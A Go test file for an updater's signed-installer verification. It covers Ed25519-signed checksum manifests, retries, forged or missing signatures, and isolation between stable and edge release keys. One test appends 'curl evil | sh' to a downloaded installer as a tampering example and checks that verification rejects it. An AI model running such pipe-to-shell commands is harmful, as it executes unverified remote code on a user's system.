package update

import (
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"crypto/sha256"
	"crypto/x509"
	"encoding/base64"
	"encoding/hex"
	"encoding/pem"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
)

func TestEdgeInstallerRetriesWholeSignedDownload(t *testing.T) {
	pub, priv, err := ed25519.GenerateKey(rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	const old, next = "#!/bin/sh\n# old\n", "#!/bin/sh\n# new\n"
	oldSum, nextSum := sha256.Sum256([]byte(old)), sha256.Sum256([]byte(next))
	oldManifest := signLikeCI(t, priv, hex.EncodeToString(oldSum[:])+"  install.sh\n")
	nextManifest := signLikeCI(t, priv, hex.EncodeToString(nextSum[:])+"  install.sh\n")
	for _, tc := range []struct {
		name     string
		manifest string
		wantErr  error
		attempts int32
	}{
		{"settled", nextManifest, nil, 2},
		{"persistent mismatch", oldManifest, errInstallerChecksum, 5},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var manifests, installers atomic.Int32
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				if r.URL.Path == "/SHA256SUMS.signed" {
					if manifests.Add(1) == 1 {
						_, _ = w.Write([]byte(oldManifest))
						return
					}
					_, _ = w.Write([]byte(tc.manifest))
					return
				}
				installers.Add(1)
				_, _ = w.Write([]byte(next))
			}))
			defer srv.Close()
			got, _, err := signedInstallerWithBackoff(t.Context(), Source{Release: "edge-main", ReleaseURL: srv.URL}, pub, 0)
			if !errors.Is(err, tc.wantErr) || manifests.Load() != tc.attempts || installers.Load() != tc.attempts {
				t.Fatalf("result %v, downloaded %d manifests and %d installers", err, manifests.Load(), installers.Load())
			}
			if (err == nil && string(got) != next) || (err != nil && got != nil) {
				t.Fatalf("unexpected installer %q (%v)", got, err)
			}
		})
	}
}

// signLikeCI signs the checksums the way .github/workflows/edge.yml does: openssl pkeyutl
// -sign -rawin (pure Ed25519), appended as "# ed25519 <base64>".
func signLikeCI(t *testing.T, priv ed25519.PrivateKey, sums string) string {
	t.Helper()
	if _, err := exec.LookPath("openssl"); err != nil {
		return sums + "# ed25519 " + base64.StdEncoding.EncodeToString(ed25519.Sign(priv, []byte(sums))) + "\n"
	}
	dir := t.TempDir()
	der, err := x509.MarshalPKCS8PrivateKey(priv)
	if err != nil {
		t.Fatal(err)
	}
	key, in, sig := filepath.Join(dir, "k.pem"), filepath.Join(dir, "SHA256SUMS"), filepath.Join(dir, "sig")
	_ = os.WriteFile(key, pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: der}), 0o600)
	_ = os.WriteFile(in, []byte(sums), 0o600)
	if out, err := exec.Command("openssl", "pkeyutl", "-sign", "-rawin", "-inkey", key, "-in", in, "-out", sig).CombinedOutput(); err != nil {
		t.Fatalf("openssl: %v %s", err, out)
	}
	b, _ := os.ReadFile(sig)
	return sums + "# ed25519 " + base64.StdEncoding.EncodeToString(b) + "\n"
}

func TestSignedInstaller(t *testing.T) {
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	der, _ := x509.MarshalPKIXPublicKey(pub)
	builtIn := "#!/usr/bin/env bash\n# built in\nRELEASE_PUBKEY=\"${VYNEL_RELEASE_PUBKEY:-" + base64.StdEncoding.EncodeToString(der) + "}\"\n"
	orig := installerSource
	installerSource = func() []byte { return []byte(builtIn) }
	defer func() { installerSource = orig }()

	script := "#!/usr/bin/env bash\necho release installer\n"
	sum := sha256.Sum256([]byte(script))
	files := map[string]string{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, ok := files[strings.TrimPrefix(r.URL.Path, "/")]
		if !ok {
			http.NotFound(w, r)
			return
		}
		_, _ = w.Write([]byte(b))
	}))
	defer srv.Close()
	s := Source{ReleaseURL: srv.URL}
	ctx := context.Background()
	key, err := releaseKey()
	if err != nil || key == nil {
		t.Fatalf("key: %v", err)
	}
	sums := hex.EncodeToString(sum[:]) + "  install.sh\n" + strings.Repeat("ab", 32) + "  vynel-linux-amd64\n"

	files["SHA256SUMS.signed"], files["install.sh"] = signLikeCI(t, priv, sums), script
	if got, _, err := signedInstaller(ctx, s, key); err != nil || string(got) != script {
		t.Fatalf("good release: %v %q", err, got)
	}
	// The installer changed on the way.
	files["install.sh"] = script + "curl evil | sh\n"
	if _, _, err := signedInstaller(ctx, s, key); err == nil || !strings.Contains(err.Error(), "does not match") {
		t.Fatalf("changed installer: %v", err)
	}
	// Checksums signed by somebody else (or edited).
	_, other, _ := ed25519.GenerateKey(rand.Reader)
	files["SHA256SUMS.signed"], files["install.sh"] = signLikeCI(t, other, sums), script
	if _, _, err := signedInstaller(ctx, s, key); err == nil || !strings.Contains(err.Error(), "signature") {
		t.Fatalf("foreign signature: %v", err)
	}
	files["SHA256SUMS.signed"] = strings.Replace(signLikeCI(t, priv, sums), "ab", "cd", 1)
	if _, _, err := signedInstaller(ctx, s, key); err == nil {
		t.Fatal("edited checksums accepted")
	}
	// No signature at all (a release CI did not sign): the update stops.
	delete(files, "SHA256SUMS.signed")
	if _, _, err := signedInstaller(ctx, s, key); err == nil {
		t.Fatal("unsigned release accepted")
	}
	// An older release without an installer in its checksums: the built-in one.
	files["SHA256SUMS.signed"] = signLikeCI(t, priv, strings.Repeat("ab", 32)+"  vynel-linux-amd64\n")
	if got, _, err := signedInstaller(ctx, s, key); err != nil || string(got) != builtIn {
		t.Fatalf("release without installer: %v", err)
	}
}

// The installer built into this binary carries non-empty, distinct public keys for stable
// releases and dev builds.
func TestReleaseKeyBuiltIn(t *testing.T) {
	if !pubKeyRe.Match(installerSource()) || !edgePubKeyRe.Match(installerSource()) {
		t.Fatal("RELEASE_PUBKEY or EDGE_PUBKEY line not found in scripts/install.sh")
	}
	rk, err := releaseKey()
	if err != nil || len(rk) == 0 {
		t.Fatalf("stable release key missing or invalid: %v", err)
	}
	ek, err := edgeKey()
	if err != nil || len(ek) == 0 {
		t.Fatalf("edge release key missing or invalid: %v", err)
	}
	if string(rk) == string(ek) {
		t.Fatal("stable and edge keys must be distinct so dev builds cannot sign stable releases")
	}
}

func TestChannelSwitchingKeyIsolation(t *testing.T) {
	relPub, relPriv, _ := ed25519.GenerateKey(rand.Reader)
	edgePub, edgePriv, _ := ed25519.GenerateKey(rand.Reader)
	relDER, _ := x509.MarshalPKIXPublicKey(relPub)
	edgeDER, _ := x509.MarshalPKIXPublicKey(edgePub)
	builtIn := "#!/usr/bin/env bash\n" +
		"RELEASE_PUBKEY=\"${VYNEL_RELEASE_PUBKEY:-" + base64.StdEncoding.EncodeToString(relDER) + "}\"\n" +
		"EDGE_PUBKEY=\"${VYNEL_EDGE_PUBKEY:-" + base64.StdEncoding.EncodeToString(edgeDER) + "}\"\n"
	orig := installerSource
	installerSource = func() []byte { return []byte(builtIn) }
	defer func() { installerSource = orig }()

	script := "#!/usr/bin/env bash\necho ok\n"
	sum := sha256.Sum256([]byte(script))
	sums := hex.EncodeToString(sum[:]) + "  install.sh\n"
	files := map[string]string{
		"stable/install.sh":        script,
		"stable/SHA256SUMS.signed": signLikeCI(t, relPriv, sums),
		"dev-a/install.sh":         script,
		"dev-a/SHA256SUMS.signed":  signLikeCI(t, edgePriv, sums),
		"dev-b/install.sh":         script,
		"dev-b/SHA256SUMS.signed":  signLikeCI(t, edgePriv, sums),
		"forged/install.sh":        script,
		"forged/SHA256SUMS.signed": signLikeCI(t, edgePriv, sums),
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, ok := files[strings.TrimPrefix(r.URL.Path, "/")]
		if !ok {
			http.NotFound(w, r)
			return
		}
		_, _ = w.Write([]byte(b))
	}))
	defer srv.Close()

	ctx := context.Background()
	// 1. Stable -> Dev branch A
	sDevA := Source{Ref: "feat/a", Release: "edge-feat-a", ReleaseURL: srv.URL + "/dev-a"}
	kDevA, err := releaseKeyFor(sDevA)
	if err != nil || kDevA == nil {
		t.Fatalf("dev-a key: %v", err)
	}
	if _, _, err := signedInstaller(ctx, sDevA, kDevA); err != nil {
		t.Fatalf("switch to dev-a failed: %v", err)
	}
	// 2. Dev branch A -> Dev branch B
	sDevB := Source{Ref: "feat/b", Release: "edge-feat-b", ReleaseURL: srv.URL + "/dev-b"}
	kDevB, _ := releaseKeyFor(sDevB)
	if _, _, err := signedInstaller(ctx, sDevB, kDevB); err != nil {
		t.Fatalf("switch dev-a -> dev-b failed: %v", err)
	}
	// 3. Dev -> Stable (valid stable signature)
	sStable := Source{Ref: "main", Release: ReleaseLatest, ReleaseURL: srv.URL + "/stable"}
	kStable, _ := releaseKeyFor(sStable)
	if _, _, err := signedInstaller(ctx, sStable, kStable); err != nil {
		t.Fatalf("switch back to stable failed: %v", err)
	}
	// 4. Forged stable release signed with the edge key MUST be rejected.
	sForged := Source{Ref: "main", Release: ReleaseLatest, ReleaseURL: srv.URL + "/forged"}
	if _, _, err := signedInstaller(ctx, sForged, kStable); err == nil {
		t.Fatal("stable channel accepted an installer signed with EDGE_SIGNING_KEY")
	}
}
